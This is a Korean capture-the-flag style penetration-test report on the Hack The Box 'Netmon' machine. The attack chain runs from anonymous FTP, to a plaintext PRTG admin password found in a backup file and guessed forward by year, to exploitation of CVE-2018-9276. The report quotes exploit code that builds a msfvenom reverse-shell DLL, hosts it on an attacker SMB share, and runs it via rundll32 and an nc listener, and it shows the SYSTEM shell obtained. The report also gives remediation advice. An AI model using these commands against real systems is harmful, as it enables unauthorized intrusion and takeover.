---
title: HTB_NETMON_windows
date: 2026-12-15 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - windows
  - ftp
  - prtg
  - cve-2018-9276
  - command-injection
  - password-pattern
toc: true
---


대상 IP: 10.129.152.67
날짜: 2026.12.15

---

## 1.0 Report – High-Level Summary

HTB_Netmon(10.129.152.67)을 대상으로 모의해킹을 수행하였다. 대상 Windows 서버는 네트워크 모니터링 솔루션인 PRTG Network Monitor를 운영 중이었다. 평가 결과, FTP 익명 로그인이 허용되어 인증 없이 시스템 파일시스템에 접근할 수 있었고, PRTG 설정 백업 파일(`.old.bak`)에 관리자 비밀번호가 평문으로 남아 있었다. 해당 비밀번호는 과거 연도(2018)를 포함하고 있었으며, 사용자가 비밀번호를 갱신할 때 연도만 변경하는 흔한 습관을 이용해 현재 비밀번호(2019)를 추론하여 관리자 웹 콘솔에 로그인하였다. 이후 PRTG의 알림(Notification) 기능에 존재하는 인증 후 명령 주입 취약점(CVE-2018-9276)을 악용하여 시스템 최고 권한(NT AUTHORITY\SYSTEM)의 쉘을 획득하였고, user 및 root 플래그를 모두 확보하였다. 별도의 권한 상승 과정 없이 최초 명령 실행 시점에 이미 SYSTEM 권한을 획득한 점이 특징이다.

### 1.1 Report – Recommendations

| 취약점 | 조치 방안 |
|---|---|
| FTP 익명 로그인 허용 | 익명 접근을 비활성화하고, 불가피할 경우 전용 디렉토리로 격리하여 시스템 드라이브 전체 노출을 차단 |
| 설정 백업 파일 내 평문 자격증명 노출 | 백업 파일의 접근 권한을 제한하고, 자격증명은 암호화 저장하거나 백업에서 제거 |
| 예측 가능한 비밀번호 패턴(연도 증가) | 강력한 비밀번호 정책 적용, 유출 정황이 있을 때만 변경하되 연도·숫자 증가식 재사용 금지 |
| PRTG 구버전 명령 주입(CVE-2018-9276) | PRTG 18.2.39 이상으로 업데이트 |
| 서비스 과도 권한(SYSTEM 구동) | PRTG 코어 서비스를 최소 권한 계정으로 구동하도록 검토 |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

```
#nmap 빠른 스캔
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.152.67

#nmap 정밀 스캔
nmap -sC -sV -p 21,80,135,139,445,5985,47001 -oN nmap/scan02.txt 10.129.152.67
```

#### Result

```
#빠른 스캔 결과
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 04:50 +0900
Warning: 10.129.152.67 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.129.152.67
Host is up (0.26s latency).
Not shown: 52069 closed tcp ports (reset), 13453 filtered tcp ports (no-response)
PORT      STATE SERVICE
21/tcp    open  ftp
80/tcp    open  http
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
5985/tcp  open  wsman
47001/tcp open  winrm
49664/tcp open  unknown
49665/tcp open  unknown
49666/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown
49669/tcp open  unknown

#정밀 스캔 결과(port 21, 80, 135, 139, 445, 5985, 47001)
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-18 04:53 +0900
Nmap scan report for 10.129.152.67
Host is up (0.54s latency).

PORT      STATE SERVICE      VERSION
21/tcp    open  ftp          Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
| ftp-anon: Anonymous FTP login allowed (FTP code 230)  <--[익명로그인 가능]
| 02-02-19  11:18PM                 1024 .rnd
| 02-25-19  09:15PM       <DIR>          inetpub
| 07-16-16  08:18AM       <DIR>          PerfLogs
| 02-25-19  09:56PM       <DIR>          Program Files
| 02-02-19  11:28PM       <DIR>          Program Files (x86)
| 02-03-19  07:08AM       <DIR>          Users
|_11-10-23  09:20AM       <DIR>          Windows
80/tcp    open  http         Indy httpd 18.1.37.13946 (Paessler PRTG bandwidth monitor)
|_http-title: Did not follow redirect to /index.htm
|_http-server-header: PRTG/18.1.37.13946  <--[PRTG version]
135/tcp   open  msrpc        Microsoft Windows RPC
139/tcp   open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
47001/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-17T19:53:28
|_  start_date: 2026-12-17T19:46:15
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 23.85 seconds

```

[http://10.129.152.67] 접속 페이지
![](/assets/img/netmon/01_PRTG_webpage%201.png)

Help page
![](/assets/img/netmon/04_PRTG_help_page.png)

#### Analysis

| PORT | STATE | SERVICE | VERSION |
| ---- | ----- | ------- | ------- |
| 21 | open | ftp | Microsoft ftpd (익명 로그인 허용) |
| 80 | open | http | Indy httpd 18.1.37.13946 (Paessler PRTG) |
| 135 | open | msrpc | Microsoft Windows RPC |
| 139 | open | netbios-ssn | Microsoft Windows netbios-ssn |
| 445 | open | microsoft-ds | SMB (Windows Server 2008 R2 - 2012) |
| 5985 | open | wsman/http | Microsoft HTTPAPI 2.0 (WinRM) |
| 47001 | open | http | Microsoft HTTPAPI 2.0 (WinRM) |

21번 FTP의 익명 로그인 허용과 80번 PRTG 웹 콘솔(버전 18.1.37.13946)이 가장 눈에 띄는 공격 표면이다. 익명 FTP는 인증 없는 파일 접근 경로가 되고, PRTG는 구체적인 버전이 노출되어 알려진 취약점 매핑이 가능하다. 445(SMB)·5985(WinRM)는 유효 자격증명 확보 시 횡적 이동/원격 접속 경로로 활용될 수 있다. 따라서 21번 익명 로그인과 80번 홈페이지를 주목해서 초기침투를 진행하겠다고 판단했다.

### 2.2 Report – Service Enumeration

#### Execution

```
# 웹 콘솔 기본 자격증명 시도 (prtgadmin:prtgadmin)
# → "Your login has failed" 실패 확인

# PRTG 버전(18.1.37.13946) 기반 취약점 검색
searchsploit prtg
# + 웹 검색으로 해당 버전 영향 CVE 식별
```

#### Result

Forgot password? 페이지 및 default login 실패
![](/assets/img/netmon/02_PRTG_login_default_page.png)
![](/assets/img/netmon/03_PRTG_default_login_fial.png)

버전 정보에 따른 취약점 검색
![](/assets/img/netmon/06_PRTG_18_1_37_vulnerability.png)

#### Analysis

| VERSION | EXPLOIT NAME | CVE | EDB-ID |
| ------- | ------------ | --- | ------ |
| 18.1.37.13946 | PRTG < 18.2.39 Authenticated Command Injection (RCE) | CVE-2018-9276 | 46527 |
| 18.1.37.13946 | PRTG < 18.2.40 Create Administrator (Missing Authorization) | CVE-2018-19410 | - |

**CVE-2018-19410**
- Description: PRTG Network Monitor 18.2.40.1683 미만에서, 인증되지 않은 원격 공격자가 조작된 HTTP 요청으로 `/public/login.htm`의 include 지시문 속성을 덮어써 `/api/adduser`를 호출함으로써 관리자 권한 계정을 생성할 수 있는 권한 부재(Missing Authorization) 취약점이다. 로컬 파일 포함(LFI) 성격도 동반한다. (CVSS 9.8)
- Prerequisites: 인증 불필요(네트워크 접근만으로 악용 가능). 대상 버전이 18.2.40.1683 미만.
- Reference: https://nvd.nist.gov/vuln/detail/CVE-2018-19410

**CVE-2018-9276**
- Description: PRTG Network Monitor 18.2.39 미만에서, 관리자 권한으로 웹 콘솔에 접근 가능한 공격자가 알림(Notification)의 EXE/Script 실행 매개변수에 조작된 입력을 삽입하여 임의의 운영체제(OS) 명령을 실행할 수 있는 명령 주입(OS Command Injection, CWE-78) 취약점이다. PRTG 코어 서비스가 SYSTEM 권한으로 구동되므로 명령 실행이 곧바로 최고 권한 RCE로 이어진다. (CVSS 7.2 High, 2025-02-04 CISA KEV 등재)
- Prerequisites: 유효한 관리자 자격증명 + 웹 콘솔 접근. 대상 버전이 18.2.39 미만.
- Reference: https://nvd.nist.gov/vuln/detail/CVE-2018-9276 , https://www.exploit-db.com/exploits/46527

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
- CVE-2018-9276 (PRTG < 18.2.39 Authenticated Command Injection)

**System Vulnerable:** 
10.129.152.67 (NETMON / Microsoft Windows Server 2016, PRTG Network Monitor 18.1.37.13946)

**Vulnerability Explanation:** 
- PRTG 알림 기능의 "Execute Program(EXE/Script)" 실행 매개변수에 대한 입력값 검증이 미흡하여, 파라미터에 명령 구분자(`;`)와 임의 명령을 삽입하면 해당 명령이 그대로 실행된다. 익스플로잇(exploit.py)의 대략적 동작은 ① `/public/checklogin.htm`에 관리자 자격증명을 POST하여 세션 쿠키 획득 → ② `/editsettings`로 알림 객체를 생성하며 실행 파라미터에 `출력파일경로;명령` 형태로 명령 주입 → ③ `/api/notificationtest.htm`로 해당 알림을 트리거하여 명령 실행, 순이다. 본 PoC는 msfvenom으로 생성한 리버스쉘 DLL을 impacket SMB 서버로 호스팅하고, 타깃이 `rundll32`로 이를 원격 로드하도록 하여 리버스쉘을 획득한다.

**Privilege Escalation Vulnerability:** 
- 별도의 권한 상승 취약점은 필요하지 않았다. PRTG 코어 서비스(PRTGCoreService)가 LocalSystem으로 구동되므로, 명령 주입으로 실행된 페이로드 역시 SYSTEM 컨텍스트로 동작하여 최초 코드 실행 시점에 이미 최고 권한이 확보되었다.

**Vulnerability Fix:** 
- PRTG를 18.2.39 이상으로 업그레이드, 설정 백업 파일 내 자격증명 제거 및 접근 권한 제한, FTP 익명 접근 차단.

**Severity:** High (관리자 자격증명 기반이나 결과적으로 RCE as SYSTEM으로 이어짐)

#### 초기 침투 (Initial Access)

FTP 익명 로그인으로 파일시스템에 접근하여 Public 사용자 바탕화면의 user 플래그를 확보한다.

```
#ftp 익명 로그인 및 파일 탐색
ftp 10.129.152.67
Connected to 10.129.152.67.
220 Microsoft FTP Service
Name (10.129.152.67:laika): anonymous
331 Anonymous access allowed, send identity (e-mail name) as password.
Password: 
230 User logged in.  <--[익명 로그인 성공]
Remote system type is Windows_NT.
ftp> pwd
Remote directory: /
ftp> ls
229 Entering Extended Passive Mode (|||49896|)
125 Data connection already open; Transfer starting.
02-02-19  11:18PM                 1024 .rnd
02-25-19  09:15PM       <DIR>          inetpub
07-16-16  08:18AM       <DIR>          PerfLogs
02-25-19  09:56PM       <DIR>          Program Files
02-02-19  11:28PM       <DIR>          Program Files (x86)
02-03-19  07:08AM       <DIR>          Users
11-10-23  09:20AM       <DIR>          Windows
226 Transfer complete.
ftp> cd Users
250 CWD command successful.
ftp> ls
229 Entering Extended Passive Mode (|||49898|)
150 Opening ASCII mode data connection.
02-25-19  10:44PM       <DIR>          Administrator
01-15-24  10:03AM       <DIR>          Public
226 Transfer complete.
ftp> cd Public
250 CWD command successful.
ftp> ls
229 Entering Extended Passive Mode (|||49900|)
125 Data connection already open; Transfer starting.
01-15-24  10:03AM       <DIR>          Desktop
02-03-19  07:05AM       <DIR>          Documents
07-16-16  08:18AM       <DIR>          Downloads
07-16-16  08:18AM       <DIR>          Music
07-16-16  08:18AM       <DIR>          Pictures
07-16-16  08:18AM       <DIR>          Videos
226 Transfer complete.
ftp> cd Desktop
250 CWD command successful.
ftp> ls
229 Entering Extended Passive Mode (|||49901|)
150 Opening ASCII mode data connection.
02-02-19  11:18PM                 1195 PRTG Enterprise Console.lnk
02-02-19  11:18PM                 1160 PRTG Network Monitor.lnk
12-17-26  02:47PM                   34 user.txt  <--[user flag]
226 Transfer complete.
ftp> get user.txt
local: user.txt remote: user.txt
229 Entering Extended Passive Mode (|||49903|)
150 Opening ASCII mode data connection.
100% |***************************************************************************************|    34        0.10 KiB/s    00:00 ETA
226 Transfer complete.
34 bytes received in 00:00 (0.10 KiB/s)
```

```
#user flag 획득
cat user.txt
<user.txt 내용>
```
> 분석: ftp 익명 로그인으로 파일 탐색을 통하여 user flag를 쉽게 획득할 수 있었다. 

#### 권한 상승 (Privilege Escalation)

FTP로 PRTG 설정 백업 파일을 내려받아 평문 관리자 비밀번호(2018)를 확보하고, 연도 패턴을 추론(2019)해 웹 콘솔에 로그인한다. 이후 CVE-2018-9276 명령 주입으로 리버스쉘을 획득하는데, PRTG 코어 서비스가 SYSTEM으로 구동되므로 곧바로 최고 권한이 확보된다.

프로그램 경로 확인
![](/assets/img/netmon/05_PRTG_manual_data_store_path.png)

```
#PTRG 경로 탐색
ftp> pwd
Remote directory: /
ftp> cd
(remote-directory) 
usage: cd remote-directory
ftp> ls
229 Entering Extended Passive Mode (|||50375|)
150 Opening ASCII mode data connection.  <--[리스트에는 programdata가 없음]
02-02-19  11:18PM                 1024 .rnd
02-25-19  09:15PM       <DIR>          inetpub
07-16-16  08:18AM       <DIR>          PerfLogs
02-25-19  09:56PM       <DIR>          Program Files
02-02-19  11:28PM       <DIR>          Program Files (x86)
02-03-19  07:08AM       <DIR>          Users
11-10-23  09:20AM       <DIR>          Windows
226 Transfer complete.
ftp> cd programdata  <--[cd로 입력하여 이동 가능]
250 CWD command successful.
ftp> dir
229 Entering Extended Passive Mode (|||50377|)
150 Opening ASCII mode data connection.
12-15-21  09:40AM       <DIR>          Corefig
02-02-19  11:15PM       <DIR>          Licenses
11-20-16  09:36PM       <DIR>          Microsoft
02-02-19  11:18PM       <DIR>          Paessler
02-03-19  07:05AM       <DIR>          regid.1991-06.com.microsoft
07-16-16  08:18AM       <DIR>          SoftwareDistribution
02-02-19  11:15PM       <DIR>          TEMP
11-20-16  09:19PM       <DIR>          USOPrivate
11-20-16  09:19PM       <DIR>          USOShared
02-25-19  09:56PM       <DIR>          VMware
226 Transfer complete.
ftp> cd Paessler
250 CWD command successful.
ftp> pwd
Remote directory: /programdata/Paessler
ftp> ls
229 Entering Extended Passive Mode (|||50379|)
150 Opening ASCII mode data connection.
12-17-26  03:28PM       <DIR>          PRTG Network Monitor
226 Transfer complete.
ftp> cd PRTG Network Monitor  <--[공백처리로 인한 에러]
usage: cd remote-directory
ftp> pwd
Remote directory: /programdata/Paessler
ftp> cd "PRTG Network Monitor"  <--[""로 공백처리]
250 CWD command successful.
```
```
#configuration 관련 파일 다운로드
ftp> pwd
Remote directory: /programdata/Paessler/PRTG Network Monitor
ftp> ls
229 Entering Extended Passive Mode (|||50384|)
125 Data connection already open; Transfer starting.
12-17-26  03:28PM       <DIR>          Configuration Auto-Backups
12-17-26  02:56PM       <DIR>          Log Database
02-02-19  11:18PM       <DIR>          Logs (Debug)
02-02-19  11:18PM       <DIR>          Logs (Sensors)
02-02-19  11:18PM       <DIR>          Logs (System)
12-17-26  02:56PM       <DIR>          Logs (Web Server)
12-17-26  02:56PM       <DIR>          Monitoring Database
02-25-19  09:54PM              1189697 PRTG Configuration.dat  <--[2019.02.25]
02-25-19  09:54PM              1189697 PRTG Configuration.old  <--[2019.02.25]
07-14-18  02:13AM              1153755 PRTG Configuration.old.bak  <--[2018.07.14]
12-17-26  03:28PM              1672901 PRTG Graph Data Cache.dat
02-25-19  10:00PM       <DIR>          Report PDFs
02-02-19  11:18PM       <DIR>          System Information Database
02-02-19  11:40PM       <DIR>          Ticket Database
02-02-19  11:18PM       <DIR>          ToDo Database
226 Transfer complete.
ftp> get "PRTG Configuration.old"
local: PRTG Configuration.old remote: PRTG Configuration.old
229 Entering Extended Passive Mode (|||50391|)
125 Data connection already open; Transfer starting.
100% |***************************************************************************************|  1161 KiB  296.74 KiB/s    00:00 ETA
226 Transfer complete.
1189697 bytes received in 00:03 (296.73 KiB/s)
ftp> get "PRTG Configuration.old.bak"
local: PRTG Configuration.old.bak remote: PRTG Configuration.old.bak
229 Entering Extended Passive Mode (|||50396|)
150 Opening ASCII mode data connection.
100% |***************************************************************************************|  1126 KiB  270.66 KiB/s    00:00 ETA
226 Transfer complete.
1153755 bytes received in 00:04 (270.64 KiB/s)
ftp> get PRTG Configuration.dat
local: Configuration.dat remote: PRTG
229 Entering Extended Passive Mode (|||50400|)
550 The system cannot find the file specified.  <--[공백 미처리로 실패]
ftp> get "PRTG Configuration.dat"
local: PRTG Configuration.dat remote: PRTG Configuration.dat
229 Entering Extended Passive Mode (|||50403|)
150 Opening ASCII mode data connection.
100% |***************************************************************************************|  1161 KiB  300.17 KiB/s    00:00 ETA
226 Transfer complete.
1189697 bytes received in 00:03 (300.15 KiB/s)
```

.bak에서 admin password 발견
![](/assets/img/netmon/07_backup_admin_password.png)

.bak password 로그인 실패
![](/assets/img/netmon/08_login_fail_backup_password.png)
> 분석: 2018년에 생성된 .bak 파일에는 비밀번호가 존재했지만, 2019년에 생성된 .old, .dat파일에는 dbpassword에 기록된 내용이 없음을 확인했다. 
> Das et al. (2014), "The Tangled Web of Password Reuse 보고서에 의하면 사람들은 비밀번호를 재사용하거나 변형하는 특징이 있으며 끝에 숫자를 붙여 그 숫자를 증가시키는 패턴이 가장 흔하다고 한다. 
> 위 보고서를 바탕으로 2019년에 생성된 파일을 기준으로 PrTg@dmin2018을 PrTg@dmin2019로 바꿔서 로그인을 시도해 보겠다. 

[prtgadmin:PrTg@dmin2019] 로그인 성공
![](/assets/img/netmon/09_success_login.png)

[CVE-2018-9276] 내용
![](/assets/img/netmon/10_cve_2018_9276.png)

[CVE-2018-19410] 내용
![](/assets/img/netmon/11_cve_2018-19410.png)
> 분석: CVE-2018-19410도 유효한 취약점으로 판단되지만 이미 관리자 권한과 웹 콘솔에 접근이 가능한 상태임으로 CVE-2018-9276을 우선 적용하도록 하겠다. 

##### 익스플로잇 코드 분석 (핵심 발췌)

사용한 PoC(`exploit.py`, A1vinSmith)의 핵심 동작만 발췌하여 분석한다. 전체 흐름은 **로그인(세션 획득) → 출력 파일 준비 → 명령 주입 → 알림 트리거 → 리버스쉘 수신** 순이다.

**1. 세션 획득 — `get_session()`**

```python
payload = "loginurl=%2Fmyaccount.htm%3Ftabid%3D2&username={}&password={}".format(user, password)  <--[관리자 자격증명을 로그인 폼 데이터로 구성]
conn.request("POST", "/public/checklogin.htm", payload, headers)  <--[PRTG 로그인 엔드포인트에 POST]
header = response.getheader('set-cookie')                          <--[응답에서 세션 쿠키 추출]
if not header:
    raise ValueError('Session not obtained...')  <--[쿠키가 없으면 실패 → 이후 모든 요청은 이 쿠키로 인증]
```

**2. 출력 파일 준비 — `createFile()`**

```python
# 알림(Notification) 객체를 생성하는 거대한 폼 데이터 중 핵심 부분
...&active_10=10&address_10=Demo+EXE+Notification+-+OutFile.bat&message_10="{}"...  <--[_10 = "Execute Program" 알림 타입 활성화]
.format(name, urllib.parse.quote_plus(fileLocation))              <--[message_10에 출력 파일 경로(tester.txt)만 삽입]
conn.request("POST", "/editsettings", payload, headers)          <--[알림 생성 요청]
objid = json.loads(response.read())['objid']                     <--[생성된 알림 객체 ID 획득]
```

**3. 명령 주입 — `prepareCommand()`** (②와 거의 동일하나 `message_10` 한 줄이 결정적으로 다름)

```python
...&address_10=Demo+EXE+Notification+-+OutFile.ps1&message_10="{};{}"...  <--[경로 뒤에 세미콜론(;)으로 명령을 이어붙임 = 명령 주입 지점]
.format(name, urllib.parse.quote_plus(fileLocation), urllib.parse.quote_plus(command))  <--[fileLocation;command 형태로 PowerShell에 전달됨]
```
> `message_10`은 원래 출력 파일 경로만 들어가야 하는 파라미터지만, 입력값 검증이 없어 `;` 뒤의 임의 명령이 그대로 실행된다. **이것이 CVE-2018-9276의 본질이다.**

**4. 알림 트리거 — `notify()`**

```python
conn.request("POST", "/api/notificationtest.htm", "id={}".format(objid), headers)  <--[생성한 알림을 테스트 실행 = 주입 명령 발동]
if 'EXE notification is queued up' not in data:                                     <--[큐 등록 성공 여부 확인]
    raise ValueError('Notify did not return the correct response.', data)
```

**5. 리버스쉘 전달 — `main`**

```python
os.system("msfvenom -p windows/shell_reverse_tcp LHOST=... LPORT=... -f dll > " + output)  <--[리버스쉘 DLL 생성]
server = smbserver.SimpleSMBServer(listenAddress=lhost, listenPort=445)  <--[impacket SMB 서버로 DLL 호스팅(445)]
command = "rundll32.exe " + shellLocation + ",0"                         <--[타깃이 원격 SMB 공유의 DLL을 rundll32로 로드·실행]
executeCommand(fileLocation, command)                                    <--[③+④ 실행 → 명령 주입 및 트리거]
os.system("nc -nvlp " + lport)                                           <--[리버스쉘 수신 대기]
```
> DLL을 타깃 디스크에 직접 올리지 않고 원격 SMB에서 로드시키는 방식이며, PRTG 서비스가 SYSTEM으로 구동되므로 `rundll32`로 실행된 페이로드도 SYSTEM 권한으로 동작한다.

```
#exploit 실행
python3 exploit.py -i 10.129.152.67 -p 80 --lhost 10.10.14.109 --lport 4000 --user prtgadmin --password PrTg@dmin2019
/home/laika/Documents/htb/netmon/script/CVE-2018-9276/exploit.py:259: SyntaxWarning: "\{" is an invalid escape sequence. Such sequences will not work in the future. Did you mean "\\{"? A raw string is also an option.
  print(event + "Hosting payload at [\\\\{}\{}]".format(lhost, shareName))
[+] [PRTG/18.1.37.13946] is Vulnerable!

[*] Exploiting [10.129.152.67:80] as [prtgadmin/PrTg@dmin2019]
[+] Session obtained for [prtgadmin:PrTg@dmin2019]
[+] File staged at [C:\Users\Public\tester.txt] successfully with objid of [2018]
[+] Session obtained for [prtgadmin:PrTg@dmin2019]
[+] Notification with objid [2018] staged for execution
[*] Generate msfvenom payload with [LHOST=10.10.14.109 LPORT=4000 OUTPUT=/tmp/pmlljjhq.dll]
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 324 bytes
Final size of dll file: 9216 bytes
[*] Config file parsed
[*] Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
[*] Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
[*] Config file parsed
[*] Hosting payload at [\\10.10.14.109\BHNLQKUG]
[+] Session obtained for [prtgadmin:PrTg@dmin2019]
[+] Command staged at [C:\Users\Public\tester.txt] successfully with objid of [2019]
[+] Session obtained for [prtgadmin:PrTg@dmin2019]
[+] Notification with objid [2019] staged for execution
[*] Attempting to kill the impacket thread
[-] Impacket will maintain its own thread for active connections, so you may find it's still listening on <LHOST>:445!
[-] ps aux | grep <script name> and kill -9 <pid> if it is still running :)
[-] The connection will eventually time out.

[+] Listening on [10.10.14.109:4000 for the reverse shell!]
listening on [any] 4000 ...
[*] Incoming connection (10.129.152.67,51829)
[*] AUTHENTICATE_MESSAGE (\,NETMON)
[*] User NETMON\ authenticated successfully
[*] :::00::aaaaaaaaaaaaaaaa
[*] NETMON\NULL: smbComReadAndX: /tmp/pmlljjhq.dll
[*] NETMON\NULL: Disconnecting Share(1:IPC$)
connect to [10.10.14.109] from (UNKNOWN) [10.129.152.67] 51833
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.
```
```
#권한 상승 및 root flag 획득
C:\Windows\system32>whoami
whoami
nt authority\system  <--[시스템 최고 권한]

C:\Users\Administrator\Desktop>dir
dir
 Directory of C:\Users\Administrator\Desktop

02/02/2019  11:35 PM    <DIR>          .
02/02/2019  11:35 PM    <DIR>          ..
12/17/2026  02:47 PM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   6,730,231,808 bytes free
```
```
#root flag 획득
C:\Users\Administrator\Desktop>type root.txt
type root.txt
<root.txt 내용>
```
> 권한 획득 원인 분석: PRTG 코어 서비스(PRTGCoreService)가 LocalSystem(NT AUTHORITY\SYSTEM) 권한으로 구동되기 때문에, 알림 기능을 통해 실행된 명령 역시 SYSTEM 컨텍스트로 동작하였다. 따라서 명령 주입이 성공하는 순간 곧바로 시스템 최고 권한이 확보되었으며, 별도의 로컬 권한 상승 단계 없이 root.txt에 접근할 수 있었다. 즉, 관리자 자격증명 획득(FTP 백업 파일) → 웹 콘솔 인증 → 명령 주입(CVE-2018-9276) → SYSTEM RCE로 공격 체인이 단절 없이 이어졌다.

**Proof:**

```
#root flag
C:\Users\Administrator\Desktop>type root.txt
type root.txt
<root.txt 내용>
```

### 2.4 Report – House Cleaning

```
#생성된 tester.txt 삭제
del C:\Users\Public\tester.txt
```

익스플로잇 과정에서 타깃에 생성된 흔적은 다음과 같으며, 본 PoC는 사용자 계정을 생성하지 않으므로 추가 관리자 계정은 남지 않았다.

| 흔적 | 위치 | 정리 여부 |
|---|---|---|
| 출력 파일 tester.txt | `C:\Users\Public\tester.txt` | 쉘에서 `del`로 삭제 완료 |
| PRTG 알림 객체 2개 (objid 2018, 2019) | PRTG 웹 콘솔 Notifications | **삭제 실패** (아래 사유) |
| 리버스쉘 DLL | 공격 머신 `/tmp/pmlljjhq.dll` | 로컬에서 제거 |

> 참고: 익스플로잇으로 생성된 PRTG 알림 객체 2개(objid 2018, 2019)는 웹 콘솔에서 삭제를 시도하였으나, 익스플로잇 이후 서버가 다운되어 80번 웹 페이지에 접근할 수 없어 삭제하지 못했다. (브라우저에 "The site could be temporarily unavailable or too busy" 메시지 반환) 지속성 설정이나 횡적 이동은 수행하지 않았으며, 남은 알림 객체는 서비스 재시작(`net stop/start PRTGCoreService`) 후 웹 콘솔에서 제거하거나, HTB 머신 리셋으로 전체 초기화가 가능하다.

---

## Debrief (참고용)

- **익명 FTP의 위험성**: 인증 없는 서비스 하나가 시스템 드라이브 전체(`C:\`) 접근으로 이어질 수 있다. 서비스 열거 시 익명 접근 가능 여부를 항상 확인한다.
- **숨김 폴더 탐색**: `ProgramData`처럼 `ls` 목록에 보이지 않아도 `cd`로 직접 경로를 입력하면 접근 가능하다. "안 보인다 = 없다"가 아니다.
- **공백 포함 경로 처리**: FTP `cd`에서 공백이 있는 디렉토리는 `""`로 감싸야 한다.
- **백업 파일 내 자격증명**: 현재 설정 파일이 아닌 과거 백업(`.old.bak`)에 평문 비밀번호가 남는 경우가 많다. 반드시 백업본까지 확인한다.
- **비밀번호 패턴 추론**: 연도·숫자를 증가시키는 갱신 습관은 유출된 과거 비밀번호로부터 현재 비밀번호를 추론하는 단서가 된다.
- **서비스 실행 컨텍스트**: SYSTEM으로 구동되는 서비스의 RCE는 별도 권한 상승 없이 즉시 최고 권한으로 이어진다. 서비스 계정 권한 점검이 중요하다.
